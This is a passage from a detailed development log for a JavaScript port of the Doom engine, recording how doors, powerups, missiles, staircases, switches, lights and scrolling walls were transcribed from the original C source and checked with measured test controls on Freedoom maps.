    **18 tics of enforced stillness, and the gate is on `P_MovePlayer` alone.** `P_PlayerThink`
    decrements `reactiontime` and skips the move entirely while it is non-zero (`p_user.c:245-251`);
    use and fire are sampled below it and are not refused. So the gate is in `thrustHeld`, the one
    function this port samples the directions in, and the clause reads it THROUGH that function
    rather than off the field — a number nothing refuses movement on is decoration. Measured: still
    for exactly 18 tics, then thrusting.

    **A W1 teleporter is spent whether or not it teleported.** `P_CrossSpecialLine` writes
    `line->special = 0` on the statement after the `EV_Teleport` call for 39 and 125, outside any
    test of its return value (`p_spec.c:658-662`, `:766-772`). A 125 whose marker is missing is dead
    for the rest of the level. Transcribed rather than improved. The spend for 125/126 is INSIDE the
    `if (!thing->player)` test, so a player crossing a monster-only line spends nothing.

    **`never-spent`'s needle became two matches and the gate caught it.** The teleport branch
    carries `if (row.once) world.spent.add(lineIndex);` one indent deeper than `fireLine`'s tail,
    and the control's needle was a substring of both. A leading newline disambiguates. The gate
    refusing the run is the only reason this was not a control silently patching the wrong line.

    **Three of the seven controls were declared from the clause rather than from the measurement,
    and all three were refused.** `monster-only-takes-a-player` could not move a count keyed on the
    ROW (the sweep chose its branch by `row.monsterOnly`, not by the outcome, so dropping the gate
    moved nothing it declared — a third outcome had to be counted). `monsters-never-cross` cannot
    move `monsterStepRefused`, which counts steps the MOVER refused and is a reading about
    `tryMove`. `teleport-ignores-the-tag` cannot move `w1TeleportFailedWithNoDestination`, because
    the outer loop over tagged sectors is untouched and a tag no sector carries still finds nothing.

    **The step-route control's standoff had to be chosen by the side and not by standability.**
    Taking the first standable spot put 16 of 16 monsters BEHIND the line: they stepped, they
    crossed, and every one was refused `back-side` — so a clause reading only "did it teleport"
    reported 0 in a correct tree. `pointOnLineSide` picks the front. And the standoff must be
    SHORTER than the monster's step, because a crossing is tested on the centre's path: a zombie
    moves 8 units a tic, so a spot 22 units out leaves the centre 14 short of the line. 13 of 16
    step through and the other 3 had their step refused; none crossed without teleporting.

417. **A closing door passed straight through the player standing under it, and nothing was raised
    anywhere.** `T_MovePlane` (`p_floor.c:46-199`) returns one of three results and this engine's
    plane movers returned only "arrived"; the `crushed` result is what makes a door reopen on a
    reader and a lift retreat. Without it the door's ceiling reaches the door's floor with the
    reader between them, every height in the sector perfectly consistent, and the reader sealed into
    the floor at full health. No screenshot and no sector reading can tell that from a correct
    engine, which is why 23 clauses in `bench/m37-doom/specials.mjs` held over it.

    Measured on E1M1's first manual door with the player in the doorway: the ceiling comes down to
    exactly **56 above the floor — the player's own height — and goes back up**, twice in 400 tics,
    and the player keeps all 100 health. `P_ThingHeightClip` (`p_map.c:530-556`) is what refuses the
    tic that would leave less.

    **The four arms of `T_MovePlane` are not one function with a sign.** The ceiling going UP cannot
    be refused at all — its crush block is inside `#if 0` (`p_floor.c:178-186`) — so an opening door
    never answers `crushed`. At the destination the plane REVERTS and still answers `pastdest`,
    because `//return crushed;` is commented out in all four arms; that is how Doom leaves a blocked
    door's sector at its open height with no thinker on it.

    **A door reopens and a lift retreats, and the two are separate transcriptions.**
    `T_VerticalDoor`'s crushed arm sends the door back up unless its type is `close` or `blazeClose`
    — "DO NOT GO BACK UP!" (`p_doors.c:151-165`) — and `T_PlatRaise` waits and descends
    (`p_plats.c:73-79`). Measured: a `close` door stops at the same 56 and keeps trying for ever,
    with a live thinker and the reader unhurt; a lift rising into the reader peaks 56 under the
    ceiling and retreats twice. `T_MoveFloor` reads only `pastdest` (`p_floor.c:216`), so a blocked
    floor is not a case there — `T_MovePlane` has already put it back.

    **A corpse is flattened rather than counted.** `PIT_ChangeSector` puts a dead thing on `S_GIBS`
    and clears `MF_SOLID`, `height` and `radius` (`p_map.c:1268-1277`), so a body in a doorway stops
    being an obstruction instead of holding the door open for ever. The same `nofit` saves a live
    reader, so one clause cannot check both: a tree that flattens nothing is indistinguishable from
    a correct one wherever nothing has died. There is no gib sprite in the shipped WAD, so the three
    field writes happen and the state does not.

    **`crushchange` is not a parameter here, and that is a measurement.** It makes
    `PIT_ChangeSector` damage 10 every FOURTH tic — `!(leveltime&3)`, not every tic, which would
    kill a 100-health player in 40 tics instead of 160. `EV_DoFloor` passes it true for one row
    (`raiseFloorCrush`) and the ceiling crushers that use it are `EV_DoCeiling`'s 6, 25, 73 and 77.
    Episode one uses none of them: the ten line specials its nine maps use and this engine lacks are
    97, 48, 126, 125, 46, 20, 138, 107, 53 and 133. A `crush` argument would be a parameter every
    caller fills with `false`, so there is none, and restoring it is part of adding a crusher. The
    consequence is visible in `--control no-crush-test`: `playerSurvivedTheDoor` HOLDS, because
    without a crusher the reader is not hurt — they are sealed. A clause reading health alone would
    be green in both worlds.

    **`P_ChangeSector` walks the sector's `blockbox` and this walks a box built from its own
    boundary lines.** The granularity differs — a blockmap cell is 128 units, so Doom over-selects — and the
    answer cannot: `P_ThingHeightClip` re-reads a thing's own position, so a thing the sector does
    not touch is clipped to the heights it already had.

    **The box read a Map with brackets, and the whole mechanism reached nothing.** `world.secLines`
    is a `Map`, so `world.secLines[secIndex]` answered `undefined`, the box was four Infinities, and
    the selection was EMPTY: `nofit` was false on every tic, the door closed through the reader, and
    the new code reported the same green as a working one. It was caught by measuring the door
    before any clause existed, and by nothing else — `--control box-selects-nothing` is that world,
    kept as the control because it is the defect that shipped for one measurement.

    **`onfloor` is read BEFORE the re-read, and that is the whole of `P_ThingHeightClip`.** A thing
    standing on the floor rides it; one in the air is only pushed when the ceiling comes for it.
    Deciding afterwards makes every thing a walker, so a floating monster is dragged down by any
    door in the room. Not given a control: episode one places no floating monster, so a control over
    it would move nothing and report PASS.

418. **Every flinch was half as long as Doom's, because `info.c` gives almost every monster TWO pain
    states and this port had one.** `S_POSS_PAIN` and `S_POSS_PAIN2` are 3 tics each
    (`info.c:323-324`) and the second is the one carrying `A_Pain`; the port drew one state of 3 and
    went straight back to the walk. A monster that recovers in half the tics closes sooner and fires
    sooner, which is the difficulty complaint it was reported as, and no frame is wrong anywhere.

    Measured per type by driving the state machine — `7:6 9:6 16:10 58:4 3001:4 3002:4 3003:4
    3004:6 3005:12 3006:6` — against `info.c`: the Cyberdemon is the one monster with a SINGLE pain
    state, at 10 tics (`info.c:826`), and the Cacodemon the one with three, `E(3) E(3) F(6)`
    (`info.c:643-645`).

    **The imp had no `pain` field at all, so it took the builder's default `"G"` where
    `S_TROO_PAIN` is frame H** (`info.c:591`) — the wrong SPRITE as well as half the length. The
    frames are asserted beside the lengths for that reason: once the field was added the length was
    right and a clause on length alone would have passed over the wrong frame.
    `--control pain-takes-the-default-frame` is that world and moves the frames and nothing else.

    **The Cacodemon's third state is written as a doubled letter and not as a third list.** `"EEFF"`
    at 3 tics is `E(3) E(3) F(3) F(3)`, and two consecutive states showing one frame are
    indistinguishable from one state of twice the length — `walk`'s own convention in this file,
    where a zombieman is `AABBCCDD` at 4. The alternative was a `painChain` of
    `[frame, tics, action]` triples for a single row.

    **A shorter flinch moves the picture too**, which is why `--control pain-is-one-state` declares
    `walkedFromSpawn` and `livePixels` beside `painRuns`: a monster that recovers in half the tics
    covers more ground over the same walk.

    **The control gate refuses a `mustHold` naming a reading that does not exist.** Both controls
    were first declared against `flinched` and `woke` — `world.stats` counters, not readings of this
    rig — and the gate reported them as "also moved", because a key absent from the base is neither
    moved nor held. A declaration is checked against the measurement and not against the prose.

419. **A powerup grants a power with a clock, and four of the six grant nothing else.**
    `P_GivePower` (`p_inter.c:531-573`) is six branches over `powertype_t`, and only two of them do
    anything a player can feel today: `pw_strength` heals to `MAXHEALTH` (`p_local.h:33`) and
    arms the fist, and `pw_ironfeet` is read by `P_PlayerInSpecialSector`.
    `pw_invulnerability`, `pw_invisibility`,
    `pw_allmap` and `pw_infrared` are each a single field write whose only reader is a renderer this
    engine does not have — a `COLORMAP` swap, `MF_SHADOW`, the automap and the light level. They are
    collected and inert, and `INERT_POWERS` names them so the inertness is DECLARED rather than
    discovered by a reader who picks one up and sees nothing.

    **The clocks are `doomdef.h`'s and are derived from `TICRATE`, never written as tics.**
    `INVULNTICS (30*TICRATE)`, `INVISTICS (60*TICRATE)`, `INFRATICS (120*TICRATE)` and
    `IRONTICS (60*TICRATE)` (`doomdef.h:259-262`). That derivation forced `TICRATE` to MOVE to the
    top of the file: `POWER_TICS` is built hundreds of lines above where `TICRATE` was declared, and
    a module-scope read of a later `const` is a temporal dead zone — the program threw
    `Cannot access 'TICRATE' before initialization` and published nothing, which is constraint 301's
    failure one scope in.

    **`pw_strength` counts UP and every other power counts DOWN**, which is `P_GivePower`'s own
    asymmetry (`player->powers[pw_strength] = 1` with no tic count) and `P_PlayerThink`'s
    (`p_user.c:472-486` decrements the others; the berserk's own figure is only read for the palette
    flash). Measured: a berserk pack heals 40 to 100, sets `readyweapon` to the fist, and its field
    is 1 and rising rather than 2100 and falling. `--control berserk-is-a-timer` makes it a timer
    and
    moves `berserkCountsUp` alone.

    **A timed power is always re-taken and its clock reset**, where the computer map is the one that
    is REFUSED a second time: `P_TouchSpecialThing`'s `MF_SPECIAL` cases call `P_GivePower` and
    return false for the map only (`p_inter.c:694-700`), so a second map is left on the floor and a
    second sphere is picked up. Measured on a planted sphere: 1050 tics, 1030 after 20 tics, taken
    again, 1050 again.

    **The readings are absolute tic counts and not equality comparisons.** `clock === first` was the
    first shape, and under `--control powers-grant-nothing` both sides are `undefined`, so the
    equality holds in both worlds and the control moved nothing — constraint 415's `barrelHasAI`
    defect, where "it was reset" and "there is no clock" produce one number.

    **`timedPowerTakenAgain` HOLDS under both grant controls, and the reason is the finding.** With
    `P_GivePower` never called the item is still taken and still reports success, which is the whole
    shape of the defect; and with the tic count forced undefined the fall-through sets the clock to
    1, which 20 tics later is 0 and therefore falsy, so the second sphere is accepted for the wrong
    reason. The defect shows in the counts and never in the acceptance.

420. **A missile has a height, and four separate clauses read it.** The port integrated `momz` and
    compared it with nothing, so the whole vertical half of a projectile's flight had no
    consequence. Each of the four is a different function in the original and each is counted
    apart, because one "it exploded" cannot say which fired.

    **The over/under test** (`PIT_CheckThing`, `p_map.c:291-297`) is what makes a missile's `z` mean
    anything to a thing. Measured on a bystander planted beside the ray at the midpoint: at the
    shooter's own height it is hurt, 200 units below it is flown over for 7 tics and takes nothing.
    **The pair is the clause.** One alone passes over an engine with no height test, the other over
    an engine that hits nothing.

    **The bystander is the instrument, and a target is not.** `P_SpawnMissile` aims `momz` at the
    TARGET's z, so a shot at something in a pit is correctly a descending shot and says nothing
    about the test. A third thing beside the ray is the only way to ask.

    **`P_ZMovement`'s two missile branches** (`p_mobj.c:283-290`, `p_mobj.c:330-347`): a missile
    reaching the floor or the ceiling explodes AT the plane and `P_ZMovement` returns. Without them
    a rocket fired down a stairwell went on through the floor to the edge of the map, and the `momz`
    a fireball carries to reach a lower target kept it descending past that target for life.

    **The same-species clause** (`p_map.c:299-315`): a monster's missile detonates on another of its
    own kind and does it NO damage, while the monster that fired it is passed through. Measured: an
    imp's fireball on an imp leaves 60 of 60 health and counts `missilesOnKin`; on a demon it does
    damage. `missilesOnKin` is counted apart from `missileHits` for that reason — a harmless
    detonation is not a hit, and folding the two would make it deal a rocket's damage. The
    Hell Knight/Baron pair is transcribed although episode one has no Hell Knight: leaving it out
    would make `sameSpecies` a test of what this WAD holds rather than of what Doom does.

    **`return !(thing->flags & MF_SOLID)` for an unshootable thing** (`p_map.c:317-321`). Every mobj
    in `world.mobjs` has a `MONSTERS` row and so is shootable, which is why this clause had nothing
    to act on and was never noticed: the unshootable solid things are the map's own furniture, in
    `world.solids`. A rocket passed through every column, tree and lamp in the game.

    **A solid thing's record said `z: 0`.** `P_SpawnMapThing` writes `ONCEILINGZ` or `ONFLOORZ`
    (`p_mobj.c:1056-1062`) and `P_SpawnMobj` resolves them (`p_mobj.c:813-820`); `spawnZ` is the one
    expression and the renderer was already its other reader. Measured: 57 of 57 records now stand
    at their own z and 51 of them are off the ground, against 6 of 57 agreeing by coincidence when
    the literal is put back. Harmless while nothing tested a height, and wrong the moment a missile
    gained one.

    **`--control furniture-is-transparent` moves `furnitureTookNoDamage` as well, and only the run
    said so.** A missile that passes through the column goes on to reach the player, so the shot
    that did no damage starts doing some. The declaration was written from the sentence first and
    corrected from the measurement.

421. **A masked middle texture is clipped to its own height and hung from the sector heights, and
    the port did neither.** Two defects in one expression, both producing the symptom a reader
    reported as "some objects are see through when it shouldn't be". Constraint 410 fixed the
    ORDER the grate is drawn in and left both of these standing.

    **`wrap` is the difference between `R_DrawColumn` and `R_DrawMaskedColumn`, and it is not a
    convenience.** A wall column repeats its texture down the whole opening. A masked column is a
    run of posts drawn once from `sprtopscreen`, and a row past the end of the texture simply has
    no post (`r_things.c:351-385`) — which is how the room behind a grate is seen at all. The port
    had one `drawColumn` doing both, taking the wall's `% tex.h`, so every grate was tiled down its
    window. Measured over all nine maps at eight headings: 2,624 rows of 38,700 the masked pass
    considers are past the end of their texture, 6.8%.

    **The floor in the clause is arithmetic and not a round number.** The refused rows must be at
    least a twentieth of the rows considered, so an implementation refusing one row in a thousand
    fails where `> 0` would pass it.

    **`R_RenderMaskedSegRange`'s `find positioning`** (`r_segs.c:243-257`) is per SEG and reads the
    sector heights: `ML_DONTPEGBOTTOM` stands the texture on the higher of the two floors, and
    otherwise it hangs from the lower of the two ceilings, both relative to `viewz`. The port
    passed `side.yOff` straight in as the starting `v`, which anchors the texture's row 0 at the top
    of whatever the clip left — so every grate in the game slid with its window instead of hanging
    where the line hangs it. The two controls are separate because the two defects are: tiling and
    anchoring move `maskedPixels` the same direction and `maskedClipped` differently (0 against
    1,982), which is the only reading that tells them apart.

    **`maskedClipped` is counted and not inferred.** `maskedPixels` falls for a dozen reasons, so a
    clause reading it alone cannot say whether the clip is the one that moved it.

422. **A staircase is a chain of steps found by floor texture, and the port built one step.**
    `EV_BuildStairs` (`p_floor.c:452-554`) raises the tagged sector, then walks that sector's own
    two-sided lines for one whose FRONT side is this sector, takes the back sector if its `floorpic`
    matches the first step's, and repeats. Only the first step carries the tag — which is why "one
    step" and "one tagged sector" look identical from the table.

    **Episode one has exactly one, and that is why nothing showed it:** special 7 on E1M3, once.
    Measured: five steps on `FLOOR5_3`, rising from 96 to 104, 112, 120, 128 and 136, settling in
    160 tics. Before this the staircase was a single 8-unit lip and the rest of E1M3 was
    unreachable.

    **The chain is linked by the TEXTURE, and dropping that test does not shorten the staircase —
    it lengthens it.** `--control stairs-ignore-the-texture` builds seven steps over two textures,
    running on into the room that shares a two-sided line with the top step.

    **`stairTics` holds under that control, measured, and a clause timing a staircase therefore
    cannot see one that is two steps too long.** The two extra steps rise 8 and 0 above their own
    floors, so the longest travel is still the fifth step's 40 units.

    **`build8` and `turbo16` are a speed/riser PAIR with a factor of sixteen between them**:
    `FLOORSPEED/4` with an 8-unit riser against `FLOORSPEED*4` with 16 (`p_floor.c:490-500`). The
    port defaulted to plain `FLOORSPEED`, so E1M3's staircase rose four times too fast with every
    arrival height correct — `--control stairs-at-floor-speed` moves the tic count and nothing else,
    which is the only reading that can see it.

    **`height += stairsize` happens BEFORE the already-moving test** (`p_floor.c:524-528`), so a
    step already in motion consumes a riser and the step after it is two risers higher. Transcribed
    as written.

    **The targets are read as a STRING and not as a count.** Five sectors all rising to 104 is five
    steps by any count, and it is `--control stairs-share-one-height` — a platform where the map
    wants a staircase.

    **100 and 127 are written from `p_spec.c`'s table and not from a map** (`p_spec.c:1124-1130`,
    `p_spec.c:1247-1253`). Episode one reaches neither, and a row left out because this WAD does not
    use it is a hole the next WAD finds.

423. **A pressed switch looks pressed, and nothing in this port ever changed a texture.** Every
    switch in the game stayed in its unpressed state for the whole milestone, so a player had no way
    to tell a switch they had thrown from one they had not — which on a map with several is the
    difference between progress and a search.

    `P_ChangeSwitchTexture` (`p_switch.c:200-263`) tests the front side's top, then middle, then
    bottom and returns on the FIRST match, so a sidedef carrying switch art in two slots changes one
    of them. `alphSwitchList` (`p_switch.c:49-97`) is transcribed whole, all three episodes' rows,
    not the nineteen the shareware episode uses: `P_InitSwitchList` filters by `gamemode` at startup
    and this port has no equivalent, and a table trimmed to the WAD in hand is a hole the next WAD
    finds.

    **`switchlist[i^1]` reads in BOTH directions off one table, and episode one needs it to.**
    Measured: 6 of the 59 switch-art lines carry an SW2 name as their UNPRESSED art, so a one-way
    SW1→SW2 map leaves them matching nothing. `--control switch-pairs-are-one-way` is that world and
    moves `switchesCarryingArt` 59 to 53.

    **`switchesCarryingArt` is 61 and `switchesChanged` 51, and the two are deliberately not
    equal.** (59 and 49 when this was written; constraint 425 added special 20, and a USE
    special with a tag is a switch, so the census moved with the table as it should.) Ten of those lines do not fire at all — their sectors already at the destination or
    already moving — and `P_UseSpecialLine` writes `if (EV_DoDoor(...)) P_ChangeSwitchTexture(...)`,
    so no texture changes on a refusal. A clause asserting the two equal would assert the port into
    a bug.

    **100 of the episode's 149 USE specials carry no switch art at all** — a door face wearing an SR
    Open Door, say — and `P_ChangeSwitchTexture` correctly matches nothing there. So "changed"
    cannot
    be scored against "pressed", and the only reading that means anything is changed against the
    lines that CARRY a switch texture.

    **`switchesChangedToTheirPartner` and not `switchesChanged` is the assertion.** Writing any
    other name moves a "changed" count just as well.

    **`useAgain` is the whole of S1 against SR, and both edges of `BUTTONTIME` are checked.** A
    one-shot switch is left pressed for good; a repeatable one goes on a button list and springs
    back after 35 tics (`p_spec.h:247`). Measured: one tic short, all 15 are still pressed; one tic
    past, all 15 have sprung back. A clause on the late edge alone passes over a button that expires
    immediately, which is `--control button-resets-at-once`.

    **The switch test is `TRIG.USE` with a target that is not `self`, and that is not a proxy.** In
    `P_UseSpecialLine` the manual doors — 1, 26, 27, 28, 31, 32, 33, 34, 117, 118 — go to
    `EV_VerticalDoor` and never reach `P_ChangeSwitchTexture` (`p_spec.c:1012-1030`). Those rows are
    exactly this table's `target: "self"` rows, because a manual door acts on the line's own back
    sector and a switch acts on a tag.

424. **A bullet fires a line special, and four switches on E1M9 could not be thrown at all.**
    `P_ShootSpecialLine` (`p_spec.c:1264-1302`) handles 24, 46 and 47; episode one uses 46 and uses
    it four times, all on E1M9, so for a milestone that map could not be finished by any means.

    **It is called BEFORE the two-sided and opening tests, and that placement is the mechanism.**
    `PTR_ShootTraverse` runs `if (li->special) P_ShootSpecialLine(...)` as the first thing it does
    with a line (`p_map.c:915-921`), so a shot that PASSES THROUGH a window still fires that
    window's shoot special. Putting it on the stopping path would make a shootable switch on a
    two-sided frame unreachable, which is most of where mappers put them. **No control for it:**
    measured, none of E1M9's four is ever passed through from a reachable spot
    (`shootLinesFiredPassingThrough` is 0), so this WAD cannot tell the two placements apart. The
    placement is transcribed and said to be untested here rather than guarded by a lever that
    reaches nothing.

    **Only 46 may be fired by a non-player** (`p_spec.c:1271-1283`) — one case and a refusing
    default — and the allowlist is asked in all three directions. A monster fires 46; a monster is
    refused 24 at the allowlist and not somewhere incidental; a player fires 24. Without the third,
    "a monster cannot fire 24" is satisfied by nothing being able to. **24 does not occur in episode
    one, so it is PLANTED on a copy of a line**: the question is about the allowlist, and leaving it
    unasked would make `MONSTER_SHOOTABLE` an assertion over a constant.

    **`TRIG.SHOOT` is excluded from `fireLine`'s non-player gate, and not because a monster may
    shoot anything.** `P_ShootSpecialLine` carries its own allowlist and neither of
    `P_UseSpecialLine`'s two tests — no `ML_SECRET` test and no consultation of the row. Running
    both gates refused a monster's bullet at the one special the original lets it fire, measured.

    **`shootLinesFrontTexChanged` is 1 and not 4, and that is correct.** Only one of the four
    carries switch art (`SW1STON2`); the others are SPACEW3 twice and SKSPINE2, plain wall, where
    `P_ChangeSwitchTexture` matches nothing. A clause asserting 4 would assert the port into a bug.

    **The standoff is searched, and the search succeeding is a reading of its own.** A guessed 48
    units put the player behind a wall for three of the four, which reads as a dead engine. A spot
    is accepted only when the trace demonstrably reaches the line.

    **A fresh world per shot.** One shared world let the monster's shot on line 167 open tag 19, and
    the player's shot at the planted 24 — also tag 19 — was then refused `already-moving`, which
    read as a player unable to fire a shoot special at all.

    **`raiseFloor` clamps to the sector's own ceiling** (`p_floor.c:371-381`), and the reading is
    the TARGET and never "it fired": an unclamped raiseFloor fires perfectly well and then raises
    the floor through its ceiling, leaving every success reading green and the room a solid block
    with the player inside it. 592 of the episode's 2,868 sectors have a lowest surrounding ceiling
    above their own, by up to 1,176 units, so the clamp is not a theoretical guard.
    `raiseFloorCrush`'s extra -8 is not written: this table has no row for it.

    **47 is owed**, because `raiseToNearestAndChange` does not exist here yet and a row pointing at
    a verb this engine lacks would be a special that reports success and does nothing.

425. **`raiseToNearestAndChange` is a PLAT that retextures its floor and stops it damaging, and the
    port had none of the four specials that use it.** 20 (S1, `p_switch.c:383-387`), 22 (W1,
    `p_spec.c:615-617`), 47 (G1, `p_spec.c:994-996`) and 95 (WR, `p_spec.c:892-895`) all call
    `EV_DoPlat(line, raiseToNearestAndChange, 0)` (`p_plats.c:185-195`).

    **Two of the episode's three uses turn a damaging nukage pit into a safe floor, which is what
    the special is for.** Measured: E1M3 line 933 raises a NUKAGE1 floor at -104 carrying sector
    special 5 to height 0, FLOOR5_2, special 0; E1M6 line 295 does the same from -128 with special
    7. The port had 22 as a plain `raiseToNextHigher` FLOOR, so a player raised the pit and went on
    taking damage standing on it — one of the shapes a reader reported as being damaged by nothing.

    **`sec->special = 0` is the line that makes it worth having**, and the original's own comment
    says so: `No more damage, if applicable`.

    **The new floor texture comes from the ACTIVATING LINE's front sector**
    (`sides[line->sidenum[0]].sector->floorpic`), not from the neighbour it rises to. That is how a
    mapper chooses what the raised floor wears. `--control rtnc-takes-the-back-texture` is the
    plausible wrong reading and leaves E1M6's pit wearing NUKAGE1 at its new height.

    **Both writes happen at CREATION and not on arrival**, so a plat that never finishes has still
    changed the texture and disarmed the floor.

    **It is a plat and not a floor, and the verb matters beyond the number**: half a lift's speed
    (`PLATSPEED/2`), and `T_PlatRaise` removes it where it arrives rather than bringing it back.

    **`plat->low` is left UNSET by the original for this type**, so a `raiseToNearestAndChange`
    rising into a player retreats towards uninitialised memory. The sector's own starting floor is
    used instead; the departure is recorded rather than reproduced.

    **`rtncSectorsRaised` is `1,1,0` and `rtncDisarmed` 2 of 3, and both zeros are correct.** E1M6
    line 1530 points at a sector already at its destination wearing the right texture with no
    special, so it fires, retextures to the same name and finishes in one tic. A clause asserting
    three of everything would assert the port into a bug.

    **`--control rtnc-is-a-floor-raise` does NOT move `rtncDisarmed`, and the compensation is worth
    keeping.** Each line is fired in its own fresh world, and line 1530 shares tag 1 with the
    demoted 22 — so in 1530's world the pit is still at -128 with special 7, and 1530 raises and
    disarms it. The disarm moves to another line rather than disappearing, and a clause counting
    disarms cannot see that world.

    **Adding special 20 moved the switch census of constraint 423 from 59/49 to 61/51.** A USE
    special with a tag is a switch, so the census tracked the table — which is the census being
    coupled to its subject rather than to a constant.

426. **An animated light is a thinker, and eighty sectors in episode one have one.** `p_lights.c`
    carries four of them and `P_SpawnSpecials` (`p_spec.c:1300-1330`) says which sector gets which.
    Measured over Freedoom's episode one: special 1 nineteen times, 2 three times, 3 twice, 8
    thirty-eight times, 12 ten times and 17 eight times. Every one of them was a static light until
    this, which is the largest single visual gap the port had left.

    **A light spawner CONSUMES the sector's special**, with the comment "nothing special about it
    during gameplay" (`p_lights.c:74`, `:130`, `:201`, `:354`). Special 4 is the one exception and
    writes its own back, being a strobe and a damaging floor at once. That clearing is why
    `P_PlayerInSpecialSector`'s `default: I_Error` is unreachable in the original, and constraint
    413 rests on it; after the spawn the only specials left on any sector in the episode are
    5, 7, 9 and 16, measured.

    **The clearing cannot be the only record of the spawn here.** Doom loads a level once and owns
    its `sector_t`; the parsed level in this port is shared with the renderer and several worlds are
    built from one copy. So `spawnSectorSpecials` writes `sec.lightKind` and `sec.baseLight` — the
    special as the WAD spelled it, and the light the WAD gave the sector — and a later `makeWorld`
    reads those instead. Without `lightKind` the first world gets its lights and every later one
    gets none; without `baseLight` a second world starts wherever the first world's flicker
    stopped. `--control lights-recorded-by-clearing-alone` and
    `--control lights-start-where-the-last-world-left-them` are those two worlds.

    **The lights live in `world.lights` and NOT in `world.thinkers`, and the split is this port's
    rather than Doom's.** Doom runs both in one thinker list and `P_RunThinkers` returns nothing;
    `runTic` here returns how many thinkers are left, and the rigs read `w.thinkers.length` as "is
    this special still running". A light never retires, so eighty permanent entries turn every such
    loop into one that runs to its own cap — measured as a door taking 3,000 tics to open and a
    `raiseToNearestAndChange` reporting 3,000 where it takes 52.

    **A strobe's two halves are 5 bright and 15 or 35 dark**, `STROBEBRIGHT` with `FASTDARK` or
    `SLOWDARK` (`p_spec.h:176-179`), measured exactly on E1M1's special 12 and E1M2's special 2. The
    dark time is the whole difference between a fast strobe and a slow one, which is why the two
    periods are asserted together: one constant passed to both spawners gives two correct-looking
    strobes with one period.

    **Specials 12 and 13 start with `count = 1` and every other light starts on a random count.**
    All six of E1M1's in-sync strobes change on the same tics — one distinct edge set, measured. A
    corridor of lamps meant to pulse as one scatters without it, and each lamp stays individually
    correct.

    **`maxtime` 64 and `mintime` 7 are MASKS and not durations.** `(P_Random() & 64) + 1` is 1 or 65
    and nothing between, so a broken light holds its bright half for two seconds or for a single
    tic; the dark half is 1 to 8. A port writing `% 64` produces every length up to 64 and never one
    of 65, which is a steady flicker where the original stutters. `--control flash-uses-a-modulus`.

    **`T_Glow` reverts the step that crossed a bound before it turns, so a glow never holds either
    end of its range.** Measured on E1M2 sector 323: bounds 176..224, visited 184..216, steps -8, 0
    and 8. **19 of the episode's 38 glows cannot move at all**, their range being 16 or less — the
    step down is reverted and so is the step up. That is the original's behaviour and is asserted
    with a figure so a reader meeting a static glow has one.

    **Firelight's floor is the darkest neighbour PLUS 16, which lands ABOVE the sector's own light
    where the sector is the darkest thing next to itself.** 3 of the episode's 8, measured. Clamping
    it to `maxlight` is the obvious repair and is wrong: `T_FireFlicker` tests the current light
    against that floor and assigns off `maxlight`, which are different numbers, so the sector
    alternates between the two and brightens rather than dims.
    `--control firelight-floors-at-the-room`.

427. **A line can change a sector's light, and the table carries ten rows for it where the episode
    uses one.** `EV_LightTurnOn` (`p_lights.c:41-78`), `EV_TurnTagLightsOff` (`:85-118`) and
    `EV_StartLightStrobing` (`:239-256`), dispatched at `p_spec.c:585-605`, `:634-636`, `:718-720`,
    `:817-829` and `p_switch.c:638-647`. Measured over Freedoom's episode one: the only use is
    E1M3's switch 138, which lights its one tagged sector from 112 to 255. The other nine rows are
    exercised by planting the special on E1M1's line 753, whose tag names three sectors — a table
    written from the original rather than from this WAD is the point, and an unimplemented special
    is silent.

    **`EV_LightTurnOn`'s `bright` is declared OUTSIDE its sector loop, and that is transcribed.**
    With `bright === 0` the first tagged sector searches its neighbours for the brightest and writes
    it; every later tagged sector is then given THAT value, because `if (!bright)` is false by the
    time it is reached. Measured on E1M1 tag 3: sectors 76, 126 and 129 sit at 192, 160 and 145 with
    brightest neighbours of 192, 160 and 160, and all three come up to 192. A per-sector search is
    the obvious repair and lights the far end of a corridor differently from the near end —
    `--control brightest-near-is-per-sector`. The search floor is 0 and not the sector's own light,
    so a "light turn on" can turn a sector DOWN.

    **`EV_TurnTagLightsOff` is per-sector where `EV_LightTurnOn` is not**, its `min` being declared
    inside the loop, and it starts from the sector's own light — so a sector no neighbour is darker
    than is left alone rather than raised. The two functions' asymmetry is a reading of the code and
    not of their names. **E1M1 tag 3 cannot see that**: each of its three sectors has a neighbour at
    or below its own light, so an own-start and a 255-start agree about all three. E1M3 tag 20 is
    the case that can — sectors 160 and 163 at 112 with no darker neighbour — and it is what
    `--control turn-off-searches-from-the-top` moves.

    **`EV_StartLightStrobing` skips a sector with `specialdata`**, so a sector whose floor is
    already moving gets no strobe and the line still counts as fired. It is the one light function
    that consults `world.active`.

    **The light branch runs BEFORE `targetsOf`, unlike every other verb, and the reason is a tag of
    0.** The first version of this said `targetsOf` refuses a tagged sector with no thinker to hang,
    and a control written on that premise moved nothing — `targetsOf` is "the sectors with this
    tag" and asks no more. The real reason is narrower and is the original's: none of the three
    light functions guards against `tag === 0`, and `P_FindSectorFromLineTag` has none either, so a
    light line with no tag acts on every UNTAGGED sector. Measured: 175 of E1M1's 182. `targetsOf`
    answers an empty list for a tagless line, which is right for a thinker and wrong for a light.
    `--control light-lines-need-a-thinker-target` is the placement-after world, and the planted
    tagless line is the one clause that can see it — the episode's own light line carries a tag and
    fires either way.

    **Adding 138 and 139 moved the switch census of constraint 423 from 61/51 to 62/52, and the
    repeatable count from 15 to 16.** A USE special with a tag is a switch, so the census tracks the
    table. Third time: the figure is coupled to its subject, which is why it keeps moving.

428. **A wall can scroll, and eleven in episode one do.** `P_UpdateSpecials`' one animating case
    (`p_spec.c:1113-1124`): special 48 adds `FRACUNIT` to its FRONT side's `textureoffset`, every
    tic. Measured over Freedoom's episode one: two lines on E1M2 and nine on E1M6, all `COMPBLUE`
    and all one-sided, and every one of them was still.

    **It is not a thinker and not a trigger, and `LINE_SPECIALS` MUST carry no row for 48.** The
    registry is a list built once at load (`p_spec.c:1335-1347`), so a 48 cannot be fired, spent or
    stopped. A row would make it all three, and the clause asserts the absence rather than assuming
    it.

    **`sidenum[0]` is the front side and the distinction is not cosmetic here.** Every special-48
    line in the episode is one-sided, so taking the back side drops all eleven and the picture is
    identical to a tree with no scroller at all — `--control walls-scroll-the-back-side`, which
    moves six readings where a reader would see nothing.

    **The offset has to be shown to reach the PICTURE.** Every other reading is arithmetic on a
    field, and a field the renderer ignores satisfies all of them. So each scroller is looked at
    from six viewpoints — three distances either side of its own midpoint, aimed at it — with the
    lights emptied so a flicker cannot move the frame, and the frame is hashed at the base offset
    and again 64 units along. 5 of 66 viewpoints differ; the rest are inside a wall, facing away, or too far
    for 64 units to land on another texel. **The first attempt at this reported 0 of 54 and was
